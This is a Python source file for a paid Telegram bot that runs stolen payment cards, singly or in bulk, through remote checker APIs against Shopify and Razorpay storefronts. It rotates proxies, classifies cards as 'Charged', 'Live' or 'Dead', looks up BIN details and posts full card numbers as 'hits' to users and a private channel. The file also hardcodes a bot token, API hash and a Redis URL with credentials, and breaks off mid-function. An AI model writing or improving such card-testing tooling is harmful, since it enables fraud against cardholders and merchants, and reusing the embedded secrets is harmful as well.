from telethon import TelegramClient, events, Button
from telethon.tl.types import KeyboardButtonCallback, KeyboardButtonStyle
from telethon.errors import UserNotParticipantError, MessageNotModifiedError, FloodWaitError
import asyncio
import aiohttp
import aiofiles
import os
import random
import time
import json
import re
from datetime import datetime, timedelta
from collections import deque
from typing import Any, Callable, Coroutine, Dict, List, Optional, Tuple
import redis.asyncio as redis

# ========== CONFIGURATION ==========
CHECKER_API_URL = 'https://web-production-b4ec9.up.railway.app/shopify?'
RAZORPAY_API_URL = 'https://web-production-9ab1.up.railway.app/razorpay?'

API_ID = 34761547
API_HASH = 'fa613ca2a4098fec32a61c1566774d49'
BOT_TOKEN = '8980372709:AAEx5vADW4xk6oZjBIzzpSmTacjApxtPny4'

ADMIN_IDS = [1140471982]
PVT_CHANNEL_ID = -1003989592745

# Upstash Redis connection
REDIS_URL = "rediss://default:gQAAAAAAAfCwAAIgcDFmODhiNmJkYzU3NTM0M2MxOTY0MzQ0MjNmOWNhYzE0YQ@willing-moccasin-127152.upstash.io:6379"
redis_client = redis.from_url(REDIS_URL, decode_responses=True)

REQUIRED_CHATS = []

PLANS = {
    "trial": {"days": 1, "credits": 3000, "price": "4$", "name": "🎁 TRIAL"},
    "bronze": {"days": 3, "credits": 8000, "price": "6$", "name": "🥉 BRONZE"},
    "silver": {"days": 7, "credits": 14000, "price": "8$", "name": "🥈 SILVER"},
    "gold": {"days": 14, "credits": 20000, "price": "16$", "name": "🥇 GOLD"},
    "platinum": {"days": 24, "credits": 30000, "price": "25$", "name": "💎 PLATINUM"},
    "custom": {"days": 0, "credits": 0, "price": "Custom", "name": "👑 CUSTOM"},
}

# File paths (global files – admin only)
SITES_FILE = 'sites.txt'
PROXY_FILE = 'proxy.txt'  # kept for admin /proxy command
BANNED_FILE = 'banned.txt'
RZ_SITES_FILE = 'rzsites.txt'

SITE_FILTERS = {
    "all": {"name": "📋 All Sites", "min": 0, "max": 999999},
    "under5": {"name": "💰 Under $5", "min": 0, "max": 5},
    "under10": {"name": "💰 Under $10", "min": 0, "max": 10},
    "under15": {"name": "💰 Under $15", "min": 0, "max": 15},
    "under20": {"name": "💰 Under $20", "min": 0, "max": 20},
    "under30": {"name": "💰 Under $30", "min": 0, "max": 30},
}

# ========== PREMIUM EMOJI IDS ==========
PREMIUM_EMOJI_IDS = {
    # Coloured circles (for button "colours")
    "🟢": "5215522595922779944",   # green – premium ID available
    "🔴": "5773788281917412000",   # red – premium ID available
    # 🟠 🔵 🟣 🟡 have no premium IDs – they appear as standard coloured circles

    # Premium emojis (all with custom emoji IDs)
    "👑": "5969740061648884524",
    "🔥": "5992204707701984780",
    "💀": "5814369173039484904",
    "✅": "6043992250831082249",
    "❌": "5215697242177939628",
    "💵": "5201873447554145566",
    "⚡": "5206666497912483143",
    "🧠": "5235475669655249963",
    "⏳": "6319083866757795213",
    "📊": "5247255725566076262",
    "📁": "5357315181649076022",
    "🛒": "4960766907113276588",
    "💎": "5462902520215002477",
    "🤖": "6057466460886799210",
    "🌐": "5447410659077661506",
    "🔧": "5206666497912483143",   # reuse bolt
    "👤": "5373012449597335010",
    "💳": "5267300544094948794",
    "📄": "6066395745139824604",
    "🔙": "6001440193058444284",
    "🧪": "5247255725566076262",
    "🔌": "5206666497912483143",
    "📥": "5357315181649076022",
    "📋": "5974235702701853774",
    "🗑": "5215697242177939628",
    "💰": "6089104607328342288",
    "⏸️": "6001440193058444284",
    "▶️": "6285315214673975495",
    "🛑": "5420323339723881652",
    # Additional emojis (from original)
    "💠": "5971837723676249096",
    "📝": "5334882760735598374",
    "🎯": "5974235702701853774",
    "🤵": "4949560993840629085",
    "📦": "6066395745139824604",
    "🔄": "5971837723676249096",
    "🚀": "6282977077427702833",
    "⚠️": "5420323339723881652",
    "🎁": "6093780439439249308",
    "🥉": "6104729414883348710",
    "🥈": "5447203607294265305",
    "🥇": "5440539497383087970",
    "💫": "5999340396432333728",
    "⭐️️": "5438496463044752972",
    "📅": "5217604963571621845",
    "⏰": "5413704112220949842",
    "🕐": "5386367538735104399",
    "💡": "5877497809241903462",
    "🔔": "5877497809241903462",
    "📢": "5334882760735598374",
    "🔑": "5307843983102204243",
}

# Footer HTML (appended to every user-facing message)
BOT_FOOTER = '\n🤖 <b>Bot By: <a href="tg://user?id=1140471982">UNKNOWNENTITY1</a> (@Unknow0nentity)</b>'

def premium_emoji(text):
    """Replace standard emojis with <tg-emoji> tags using premium IDs."""
    if not text:
        return text
    for emoji, doc_id in PREMIUM_EMOJI_IDS.items():
        text = text.replace(emoji, f'<tg-emoji emoji-id="{doc_id}">{emoji}</tg-emoji>')
    text = ''.join(ch for ch in text if ord(ch) >= 32 or ch == '\n')
    return text

# ========== BOT INITIALIZATION ==========
bot = TelegramClient('fastxprobe_chkr_BOT', API_ID, API_HASH).start(bot_token=BOT_TOKEN)

# ========== USER STATE MACHINE ==========
# Tracks what input the bot is expecting from a user
# Values: None, "expecting_shopify_single", "expecting_shopify_mass",
#         "expecting_razorpay_single", "expecting_razorpay_mass",
#         "expecting_proxy_upload"
user_states: Dict[int, str] = {}

def set_user_state(user_id: int, state: Optional[str]):
    user_states[user_id] = state

def get_user_state(user_id: int) -> Optional[str]:
    return user_states.get(user_id)

def clear_user_state(user_id: int):
    user_states.pop(user_id, None)

# ========== INLINE KEYBOARD BUILDERS ==========
def _btn(text: str, data: str, emoji_key: str = None):
    """Build a KeyboardButtonCallback with optional premium emoji icon.

    Uses KeyboardButtonStyle(icon=...) to set the premium custom emoji
    icon (icon_custom_emoji_id in Bot API). Coloured circle emojis
    (🟢🔴🟠🔵🟣🟡) in button text give the illusion of coloured buttons.
    """
    emoji_id = PREMIUM_EMOJI_IDS.get(emoji_key) if emoji_key else None
    if emoji_id:
        style = KeyboardButtonStyle(icon=int(emoji_id))
        return KeyboardButtonCallback(text=text, data=data.encode(), style=style)
    return KeyboardButtonCallback(text=text, data=data.encode())

def main_keyboard():
    return [
        [_btn("🟢 Shopify", "menu_shopify", "🟢")],
        [_btn("🔵 Razorpay", "menu_razorpay", "🔵")],
        [_btn("🟣 Tools", "menu_tools", "🟣")],
        [_btn("🟡 My Account", "menu_account", "🟡")],
    ]

def shopify_keyboard():
    return [
        [_btn("💳 Single Check", "shopify_single", "💳")],
        [_btn("📄 Mass Check", "shopify_mass", "📄")],
        [_btn("🔙 Back", "menu_main", "🔙")],
    ]

def razorpay_keyboard():
    return [
        [_btn("💳 Single Check", "rz_single", "💳")],
        [_btn("📄 Mass Check", "rz_mass", "📄")],
        [_btn("🔙 Back", "menu_main", "🔙")],
    ]

def tools_keyboard(is_admin_user: bool = False):
    rows = []
    if is_admin_user:
        rows.append([_btn("🌐 Test Shopify Sites", "tool_test_shopify_sites", "🌐")])
        rows.append([_btn("🧪 Test Razorpay Sites", "tool_test_rz_sites", "🧪")])
    rows.append([_btn("🔌 Test My Proxies", "tool_test_proxies", "🔌")])
    rows.append([_btn("📥 Upload Proxies", "tool_upload_proxies", "📥")])
    rows.append([_btn("📋 My Proxies", "tool_list_proxies", "📋")])
    rows.append([_btn("🗑 Clear Proxies", "tool_clear_proxies", "🗑")])
    rows.append([_btn("💰 Price Filter", "tool_price_filter", "💰")])
    rows.append([_btn("🔙 Back", "menu_main", "🔙")])
    return rows

def price_filter_keyboard():
    return [
        [_btn("💰 Under $5", "filter_under5", "💰")],
        [_btn("💰 Under $10", "filter_under10", "💰")],
        [_btn("💰 Under $15", "filter_under15", "💰")],
        [_btn("💰 Under $20", "filter_under20", "💰")],
        [_btn("💰 Under $30", "filter_under30", "💰")],
        [_btn("📋 All Sites", "filter_all", "📋")],
        [_btn("🔙 Back to Tools", "menu_tools", "🔙")],
    ]

def progress_keyboard():
    return [
        [_btn("🟠 Pause", "pause", "🟠"), _btn("🟢 Resume", "resume", "🟢")],
        [_btn("🔴 Stop", "stop", "🔴")],
    ]

def back_to_main_keyboard():
    return [[_btn("🔙 Back to Main", "menu_main", "🔙")]]

# ========== HELPER FUNCTIONS ==========
def is_admin(user_id):
    return user_id in ADMIN_IDS

# ========== RATE LIMITER ==========
class RateLimiter:
    def __init__(self, max_calls: int = 25, period: float = 1.0):
        self.max_calls = max_calls
        self.period = period
        self.calls = deque()
        self._lock = asyncio.Lock()

    async def acquire(self):
        async with self._lock:
            now = time.monotonic()
            while self.calls and self.calls[0] <= now - self.period:
                self.calls.popleft()
            if len(self.calls) >= self.max_calls:
                sleep_time = self.calls[0] - (now - self.period) + 0.05
                await asyncio.sleep(sleep_time)
                return await self.acquire()
            self.calls.append(now)

rate_limiter = RateLimiter(max_calls=25, period=1.0)

async def safe_send_message(entity, message, **kwargs):
    await rate_limiter.acquire()
    if 'parse_mode' in kwargs and kwargs['parse_mode'] == 'html':
        message = premium_emoji(message)
    for attempt in range(3):
        try:
            return await bot.send_message(entity, message, **kwargs)
        except FloodWaitError as e:
            print(f"⚠️ FloodWait: sleeping {e.seconds}s")
            await asyncio.sleep(e.seconds + 1)
            continue
        except Exception as e:
            print(f"⚠️ send error (attempt {attempt+1}): {e}")
            if attempt < 2:
                await asyncio.sleep(0.5)
                continue
            raise
    raise Exception("Failed to send message after retries")

async def safe_edit_message(entity, message_id, text, **kwargs):
    await rate_limiter.acquire()
    if 'parse_mode' in kwargs and kwargs['parse_mode'] == 'html':
        text = premium_emoji(text)
    for attempt in range(3):
        try:
            return await bot.edit_message(entity, message_id, text, **kwargs)
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds + 1)
            continue
        except MessageNotModifiedError:
            return
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(0.5)
                continue
            raise

# ========== CREDITS SYSTEM (Redis) ==========
async def get_user_credits(user_id):
    credits = await redis_client.get(f"credits:{user_id}")
    return int(credits) if credits else 0

async def add_credits(user_id, amount):
    await redis_client.incrby(f"credits:{user_id}", amount)

async def remove_credits(user_id, amount):
    await redis_client.decrby(f"credits:{user_id}", amount)
    current = await get_user_credits(user_id)
    if current < 0:
        await redis_client.set(f"credits:{user_id}", 0)

async def deduct_credit(user_id, amount=1):
    current = await get_user_credits(user_id)
    if current >= amount:
        await remove_credits(user_id, amount)
        return True, current - amount
    return False, current

# ========== PER-USER PROXY MANAGEMENT (Redis) ==========
async def get_user_proxies(user_id) -> List[str]:
    data = await redis_client.get(f"proxies:{user_id}")
    if not data:
        return []
    try:
        return json.loads(data)
    except:
        return []

async def set_user_proxies(user_id, proxies: List[str]):
    await redis_client.set(f"proxies:{user_id}", json.dumps(proxies))

async def add_user_proxies(user_id, new_proxies: List[str]):
    current = await get_user_proxies(user_id)
    added = []
    already = []
    for p in new_proxies:
        if p not in current:
            current.append(p)
            added.append(p)
        else:
            already.append(p)
    await set_user_proxies(user_id, current)
    return added, already

async def clear_user_proxies(user_id):
    await redis_client.delete(f"proxies:{user_id}")

async def get_user_proxy_count(user_id) -> int:
    return len(await get_user_proxies(user_id))

# ========== PER-USER PRICE FILTER (Redis) ==========
async def get_user_filter(user_id) -> str:
    f = await redis_client.get(f"filter:{user_id}")
    return f if f and f in SITE_FILTERS else "all"

async def set_user_filter(user_id, filter_key: str):
    await redis_client.set(f"filter:{user_id}", filter_key)

# ========== PREMIUM KEYS & USERS ==========
async def generate_premium_key(plan_key, days, credits):
    import string
    key = ''.join(random.choices(string.ascii_uppercase + string.digits, k=12))
    key_data = json.dumps({
        "type": "premium", "plan": plan_key, "days": days,
        "credits": credits, "used": False,
        "created_at": datetime.now().isoformat()
    })
    await redis_client.setex(f"premium_key:{key}", 86400 * 30, key_data)
    return key

async def redeem_premium_key(key, user_id):
    key_data = await redis_client.get(f"premium_key:{key}")
    if not key_data:
        return False, "Invalid premium key"
    data = json.loads(key_data)
    if data["used"]:
        return False, "Key already used"
    if await is_premium(user_id):
        return False, "You already have premium access"
    days = data["days"]
    credits = data["credits"]
    plan_key = data["plan"]
    await add_premium_user(user_id, plan_key, days, credits)
    data["used"] = True
    data["used_by"] = user_id
    data["used_at"] = datetime.now().isoformat()
    await redis_client.setex(f"premium_key:{key}", 86400 * 30, json.dumps(data))
    if plan_key == 'custom':
        return True, f"Redeemed custom premium: {days} days + {credits} credits!"
    else:
        return True, f"Redeemed {PLANS[plan_key]['name']} plan! {days} days + {credits} credits!"

async def is_premium(user_id):
    expiry = await redis_client.get(f"premium_expiry:{user_id}")
    if not expiry:
        return False
    expiry_dt = datetime.fromisoformat(expiry)
    if datetime.now() > expiry_dt:
        await redis_client.delete(f"premium_expiry:{user_id}")
        await redis_client.delete(f"premium_plan:{user_id}")
        return False
    return True

async def get_user_plan_name(user_id):
    plan_key = await redis_client.get(f"premium_plan:{user_id}")
    if not plan_key:
        return "FREE"
    if plan_key == "custom":
        return "👑 CUSTOM"
    if plan_key in PLANS:
        return PLANS[plan_key]['name']
    return "CUSTOM"

async def add_premium_user(user_id, plan_key, days, credits):
    expiry = datetime.now() + timedelta(days=days)
    await redis_client.setex(f"premium_expiry:{user_id}", days * 86400, expiry.isoformat())
    await redis_client.set(f"premium_plan:{user_id}", plan_key)
    await add_credits(user_id, credits)
    await redis_client.set(f"premium_days:{user_id}", days)
    await redis_client.set(f"premium_added_at:{user_id}", datetime.now().isoformat())

# ========== CREDIT KEYS ==========
async def generate_credit_key(amount):
    import string
    key = ''.join(random.choices(string.ascii_uppercase + string.digits, k=12))
    key_data = json.dumps({
        "credits": amount, "used": False,
        "created_at": datetime.now().isoformat()
    })
    await redis_client.setex(f"credit_key:{key}", 86400 * 30, key_data)
    return key

async def redeem_credit_key(key, user_id):
    key_data = await redis_client.get(f"credit_key:{key}")
    if not key_data:
        return False, "Invalid credit key"
    data = json.loads(key_data)
    if data["used"]:
        return False, "Key already used"
    credits = data["credits"]
    await add_credits(user_id, credits)
    data["used"] = True
    data["used_by"] = user_id
    data["used_at"] = datetime.now().isoformat()
    await redis_client.setex(f"credit_key:{key}", 86400 * 30, json.dumps(data))
    return True, credits

# ========== FILE HELPERS ==========
def get_file_lines(filepath):
    if not os.path.exists(filepath):
        return []
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            return [line.strip() for line in f if line.strip()]
    except:
        return []

def load_banned_users():
    return get_file_lines(BANNED_FILE)

def is_banned(user_id):
    banned = load_banned_users()
    return str(user_id) in banned

def ban_user(user_id):
    with open(BANNED_FILE, 'a', encoding='utf-8') as f:
        f.write(f"{user_id}\n")

def unban_user(user_id):
    banned = load_banned_users()
    if str(user_id) in banned:
        banned.remove(str(user_id))
        with open(BANNED_FILE, 'w', encoding='utf-8') as f:
            for uid in banned:
                f.write(f"{uid}\n")

def load_sites():
    return get_file_lines(SITES_FILE)

def load_rz_sites():
    return get_file_lines(RZ_SITES_FILE)

def load_proxies():
    return get_file_lines(PROXY_FILE)

def add_site(site_url):
    sites = load_sites()
    if site_url in sites:
        return False, "Site already exists"
    with open(SITES_FILE, 'a', encoding='utf-8') as f:
        f.write(f"{site_url}\n")
    return True, "Site added successfully"

def add_rz_site(site_url):
    sites = load_rz_sites()
    if site_url in sites:
        return False, "Razorpay site already exists"
    with open(RZ_SITES_FILE, 'a', encoding='utf-8') as f:
        f.write(f"{site_url}\n")
    return True, "Razorpay site added successfully"

def add_rz_sites_bulk(site_urls):
    current_sites = load_rz_sites()
    added = []
    already = []
    for site in site_urls:
        if site not in current_sites:
            added.append(site)
        else:
            already.append(site)
    if added:
        with open(RZ_SITES_FILE, 'a', encoding='utf-8') as f:
            for site in added:
                f.write(f"{site}\n")
    return added, already

def remove_rz_site(site_url):
    sites = load_rz_sites()
    if site_url not in sites:
        return False, "Razorpay site not found"
    new_sites = [s for s in sites if s != site_url]
    with open(RZ_SITES_FILE, 'w', encoding='utf-8') as f:
        for site in new_sites:
            f.write(f"{site}\n")
    return True, "Razorpay site removed successfully"

def add_sites_bulk(site_urls):
    current_sites = load_sites()
    added = []
    already = []
    for site in site_urls:
        if site not in current_sites:
            added.append(site)
        else:
            already.append(site)
    if added:
        with open(SITES_FILE, 'a', encoding='utf-8') as f:
            for site in added:
                f.write(f"{site}\n")
    return added, already

def remove_site(site_url):
    sites = load_sites()
    if site_url not in sites:
        return False, "Site not found"
    new_sites = [s for s in sites if s != site_url]
    with open(SITES_FILE, 'w', encoding='utf-8') as f:
        for site in new_sites:
            f.write(f"{site}\n")
    return True, "Site removed successfully"

def get_site_name(site_url):
    try:
        domain = site_url.replace('https://', '').replace('http://', '').replace('www.', '')
        if '.myshopify.com' in domain:
            name = domain.split('.myshopify.com')[0]
        elif 'razorpay.me' in domain:
            name = domain.split('razorpay.me/@')[1] if '@' in domain else domain.split('/')[-1]
        elif 'pages.razorpay.com' in domain:
            name = domain.split('pages.razorpay.com/')[1] if '/' in domain else domain
        else:
            name = domain.split('/')[0]
        return name[:20]
    except:
        return "Unknown"

# ========== HIT NOTIFICATIONS ==========
async def send_realtime_hit_to_user(user_id, hit_type, card, response_msg, gateway, price, site=None, checker_type="SHOPIFY"):
    if hit_type == "CHARGED":
        status_emoji = "✅"
        status_text = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝"
    else:
        status_emoji = "💫"
        status_text = "𝐋𝐢𝐯𝐞"
    clean_msg = clean_response_message(response_msg)
    bin_num = card.split('|')[0][:6]
    brand, bin_type, level, bank, country, flag = await get_bin_info(bin_num)
    site_display = get_site_name(site) if site else gateway
    header = "⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝐒𝐇𝐎𝐏𝐈𝐅𝐘 💳⚡" if checker_type == "SHOPIFY" else "⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝗥𝗔𝗭𝗢𝗥𝗣𝗔𝗬 💳⚡"
    message = f"""<b>{header}</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐇𝐢𝐭 𝐅𝐨𝐮𝐧𝐝!</b>
<blockquote>{status_emoji} Status: {status_text}</blockquote>
<blockquote>💳 Card: <code>{card}</code></blockquote>
<blockquote>📝 Response: {clean_msg[:150]}</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 💫 {site_display} | 💰 {price}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>
<b>🎯💠 𝐁𝐈𝐍 𝐈𝐧𝐟𝐨</b>
<pre>𝗕𝗜𝗡 𝗜𝗻𝗳𝗼: {brand} - {bin_type} - {level}
𝗕𝗮𝗻𝗸: {bank}
𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}</pre>
<b>━━━━━━━━━━━━━━━━━</b>"""
    message += BOT_FOOTER
    await safe_send_message(user_id, message, parse_mode='html')

async def send_log_to_channel(response_msg, gateway, price, username, user_id, checker_type="SHOPIFY"):
    clean_msg = clean_response_message(response_msg)
    header = "💎 SHOPIFY CHARGED HIT" if checker_type == "SHOPIFY" else "💎 RAZORPAY CHARGED HIT"
    user_display = username if username else str(user_id)
    plan_name = await get_user_plan_name(user_id)
    log_message = f"""<b>{header}</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>Response ━</b> {clean_msg[:100]}
<b>Gateway ━</b> {gateway}
<b>Price ━</b> {price} 🔥
<b>━━━━━━━━━━━━━━━━━</b>
<b>User ━</b> <a href="tg://user?id={user_id}">{user_display}</a> ({plan_name})"""
    await safe_send_message(PVT_CHANNEL_ID, log_message, parse_mode='html')

def clean_response_message(msg):
    if not msg:
        return "No response"
    if msg.startswith("Site errors:"):
        msg = msg.replace("Site errors:", "").strip()
    if msg.startswith("Error:"):
        msg = msg.replace("Error:", "").strip()
    return msg if msg else "Unknown"

# ========== CARD CHECKING CORE ==========
_DEAD_INDICATORS = (
    'receipt id is empty', 'handle is empty', 'product id is empty',
    'tax amount is empty', 'payment method identifier is empty',
    'invalid url', 'error in 1st req', 'error in 1 req',
    'cloudflare', 'connection failed', 'timed out',
    'access denied', 'tlsv1 alert', 'ssl routines',
    'could not resolve', 'domain name not found',
    'name or service not known', 'openssl ssl_connect',
    'empty reply from server', 'httperror504', 'http error',
    'timeout', 'unreachable', 'ssl error',
    '502', '503', '504', 'bad gateway', 'service unavailable',
    'gateway timeout', 'network error', 'connection reset',
    'failed to detect product', 'failed to create checkout',
    'failed to tokenize card', 'failed to get proposal data',
    'submit rejected', 'submit rejected:', 'handle error', 'http 404',
    'delivery_delivery_line_detail_changed', 'delivery_address2_required',
    'url rejected', 'malformed input', 'amount_too_small', 'amount too small',
    'site dead', 'captcha_required', 'captcha required', 'site errors', 'failed',
    'all products sold out', 'no_session_token', 'tokenize_fail',
)

def extract_cc(text):
    pattern = r'(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})'
    matches = re.findall(pattern, text)
    cards = []
    for match in matches:
        card, month, year, cvv = match
        if len(year) == 2:
            year = '20' + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards

def is_dead_site_error(error_msg):
    if not error_msg:
        return True
    error_lower = str(error_msg).lower()
    return any(keyword in error_lower for keyword in _DEAD_INDICATORS)

async def get_bin_info(card_number):
    try:
        bin_number = card_number[:6]
        timeout = aiohttp.ClientTimeout(total=10)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f'https://bins.antipublic.cc/bins/{bin_number}') as res:
                if res.status != 200:
                    return '-', '-', '-', '-', '-', ''
                data = await res.json()
                brand = data.get('brand', '-')
                bin_type = data.get('type', '-')
                level = data.get('level', '-')
                bank = data.get('bank', '-')
                country = data.get('country_name', '-')
                flag = data.get('country_flag', '')
                return brand, bin_type, level, bank, country, flag
    except Exception:
        return '-', '-', '-', '-', '-', ''

# ========== SHOPIFY CHECKING ==========
async def check_card(card, site, proxy):
    try:
        parts = card.split('|')
        if len(parts) != 4:
            return {'status': 'Invalid Format', 'message': 'Invalid card format', 'card': card}
        params = {'cc': card, 'site': site, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=120)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(CHECKER_API_URL, params=params) as resp:
                raw = await resp.json(content_type=None)
        response_msg = raw.get('Response', '')
        price = raw.get('Price', '-')
        gate = raw.get('Gate', 'Shopify Payments')
        status = raw.get('Status', '')
        if is_dead_site_error(response_msg):
            return {'status': 'Site Error', 'message': response_msg, 'card': card, 'retry': True, 'gateway': gate, 'price': price, 'site': site}
        response_lower = response_msg.lower()
        if status == 'Charged' or 'order completed' in response_lower or '💎' in response_msg or 'order_placed' in response_lower or 'ORDER_PLACED' in response_msg:
            return {'status': 'Charged', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}
        elif 'cloudflare bypass failed' in response_lower:
            return {'status': 'Site Error', 'message': 'Cloudflare spotted', 'card': card, 'retry': True, 'gateway': gate, 'price': price, 'site': site}
        elif 'thank you' in response_lower or 'payment successful' in response_lower:
            return {'status': 'Charged', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}
        elif status == 'Approved' or any(key in response_lower for key in [
            'approved', 'success', 'insufficient_funds', 'insufficient funds',
            'invalid_cvv', 'incorrect_cvv', 'invalid_cvc', 'incorrect_cvc',
            'invalid cvv', 'incorrect cvv', 'invalid cvc', 'incorrect cvc',
            'incorrect_zip', 'incorrect zip'
        ]):
            return {'status': 'Approved', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}
        else:
            return {'status': 'Dead', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}
    except asyncio.TimeoutError:
        return {'status': 'Site Error', 'message': 'Request timeout', 'card': card, 'retry': True, 'site': site}
    except Exception as e:
        error_msg = str(e)
        if is_dead_site_error(error_msg):
            return {'status': 'Site Error', 'message': error_msg, 'card': card, 'retry': True, 'site': site}
        return {'status': 'Dead', 'message': error_msg, 'card': card, 'gateway': 'Unknown', 'price': '-', 'site': site}

async def check_card_with_retry(card, sites, proxies, max_retries=2):
    if not sites:
        return {'status': 'Dead', 'message': 'No sites available', 'card': card, 'gateway': 'Unknown', 'price': '-'}
    if not proxies:
        return {'status': 'Dead', 'message': 'No proxies available', 'card': card, 'gateway': 'Unknown', 'price': '-'}
    last_result = None
    for attempt in range(max_retries):
        site = random.choice(sites)
        proxy = random.choice(proxies)
        result = await check_card(card, site, proxy)
        if not result.get('retry'):
            return result
        last_result = result
        if attempt < max_retries - 1:
            await asyncio.sleep(0.3)
    if last_result:
        return {'status': 'Dead', 'message': f'Site errors: {last_result["message"]}', 'card': card, 'gateway': last_result.get('gateway', 'Unknown'), 'price': last_result.get('price', '-'), 'site': last_result.get('site', 'Multiple')}
    return {'status': 'Dead', 'message': 'Max retries exceeded', 'card': card, 'gateway': 'Unknown', 'price': '-'}

# ========== RAZORPAY CHECKING ==========
async def check_rz_card(card, site, proxy):
    try:
        parts = card.split('|')
        if len(parts) != 4:
            return {'status': 'Invalid Format', 'message': 'Invalid card format', 'card': card}
        params = {'cc': card, 'site': site, 'proxy': proxy}
        timeout = aiohttp.ClientTimeout(total=60)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(RAZORPAY_API_URL, params=params) as resp:
                if resp.status != 200:
                    return {'status': 'Site Error', 'message': f'HTTP {resp.status}', 'card': card, 'retry': True, 'site': site}
                raw = await resp.json()
        if not isinstance(raw, dict):
            return {'status': 'Dead', 'message': f'Invalid API response: {str(raw)[:100]}', 'card': card, 'gateway': 'Razorpay', 'price': '-'}
        status = str(raw.get('status', '')).lower()
        response_msg = str(raw.get('response', '')) if raw.get('response') is not None else ''
        price = raw.get('amount', raw.get('price', '-'))
        if price is None:
            price = '-'
        gate = raw.get('gateway', 'Razorpay')
        error_code = str(raw.get('code', ''))
        if error_code == 'None':
            error_code = ''
        if response_msg and response_msg.startswith("Site errors:"):
            response_msg = response_msg.replace("Site errors:", "").strip()
        if not response_msg:
            response_msg = error_code if error_code else status
        if is_dead_site_error(response_msg) or is_dead_site_error(error_code):
            return {'status': 'Site Error', 'message': response_msg or error_code, 'card': card, 'retry': True, 'gateway': gate, 'price': price, 'site': site}
        response_lower = response_msg.lower()
        charged_keywords = ['thank', 'success', 'succeeded', 'approved', 'charged', 'completed', 'payment successful']
        if any(k in response_lower for k in charged_keywords) or status in ['charged', 'success', 'approved', 'completed']:
            return {'status': 'Charged', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}
        if 'insufficient' in response_lower or 'insufficient funds' in response_lower:
            return {'status': 'Approved', 'message': response_msg, 'card': card, 'site': site, 'gateway': gate, 'price': price}
        return {'status': 'Dead', 'message': response_msg if response_msg else 'Card declined', 'card': card, 'site': site, 'gateway': gate, 'price': price}
    except asyncio.TimeoutError:
        return {'status': 'Site Error', 'message': 'Request timeout', 'card': card, 'retry': True, 'site': site}
    except Exception as e:
        error_msg = str(e)
        if is_dead_site_error(error_msg):
            return {'status': 'Site Error', 'message': error_msg, 'card': card, 'retry': True, 'site': site}
        return {'status': 'Dead', 'message': error_msg, 'card': card, 'gateway': 'Razorpay', 'price': '-', 'site': site}

async def check_rz_card_with_retry(card, sites, proxies, max_retries=2):
    if not sites:
        return {'status': 'Dead', 'message': 'No Razorpay sites available', 'card': card, 'gateway': 'Razorpay', 'price': '-'}
    if not proxies:
        return {'status': 'Dead', 'message': 'No proxies available', 'card': card, 'gateway': 'Razorpay', 'price': '-'}
    last_result = None
    for attempt in range(max_retries):
        site = random.choice(sites)
        proxy = random.choice(proxies)
        result = await check_rz_card(card, site, proxy)
        if not result.get('retry'):
            return result
        last_result = result
        if attempt < max_retries - 1:
            await asyncio.sleep(0.3)
    if last_result:
        clean_msg = clean_response_message(last_result["message"])
        return {'status': 'Dead', 'message': clean_msg, 'card': card, 'gateway': 'Razorpay', 'price': '-', 'site': last_result.get('site', 'Multiple')}
    return {'status': 'Dead', 'message': 'Max retries exceeded', 'card': card, 'gateway': 'Razorpay', 'price': '-'}

# ========== PROGRESS UPDATE ==========
async def update_progress(user_id, message_id, results, current_attempt_count, checker_type="SHOPIFY", update_every=1):
    if current_attempt_count % update_every != 0 and current_attempt_count != results['total']:
        return
    elapsed = int(time.time() - results['start_time'])
    hours = elapsed // 3600
    minutes = (elapsed % 3600) // 60
    seconds = elapsed % 60
    remaining_credits = await get_user_credits(user_id)
    gateway = results['charged'][0]['gateway'] if results['charged'] else (results['approved'][0]['gateway'] if results['approved'] else ('Razorpay' if checker_type == "RAZORPAY" else 'Unknown'))
    header = "⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝐒𝐇𝐎𝐏𝐈𝐅𝐘 💳⚡" if checker_type == "SHOPIFY" else "⚡💳 #𝗣𝗥𝗢𝗕𝗘 𝗥𝗔𝗭𝗢𝗥𝗣𝗔𝗬 💳⚡"
    progress_percent = (current_attempt_count / results['total']) * 100
    bar_length = 20
    filled = int(bar_length * current_attempt_count / results['total'])
    progress_bar = "█" * filled + "░" * (bar_length - filled)
    progress_text = f"""<b>{header}</b>
<b>━━━━━━━━━━━━━━━━━</b>
<b>⚡💠 𝐏𝐫𝐨𝐠𝐫𝐞𝐬𝐬</b>
<blockquote>💳 Total: {results['total']} | ✅ Charged: {len(results['charged'])} | 💫 Live: {len(results['approved'])} | ❌ Dead: {len(results['dead'])}</blockquote>
<blockquote>📊 Checked: {current_attempt_count}/{results['total']} [{progress_bar}] {progress_percent:.1f}%</blockquote>
<blockquote>🌐 𝐆𝐚𝐭𝐞𝐰𝐚𝐲: 💫 {gateway}</blockquote>
<blockquote>⏱️ Time: {hours}h {minutes}m {seconds}s</blockquote>
<blockquote>💰 Credits Left: {remaining_credits}</blockquote>
<b>━━━━━━━━━━━━━━━━━</b>"""
    buttons = progress_keyboard()
    try:
        await safe_edit_message(user_id, message_id, progress_text, buttons=buttons, parse_mode='html')
    except Exception as e:
        print(f"Progress update error: {e}")

# ========== FINAL RESULTS ==========
async def send_final_results(user_id, results, checker_type="SHOPIFY"):
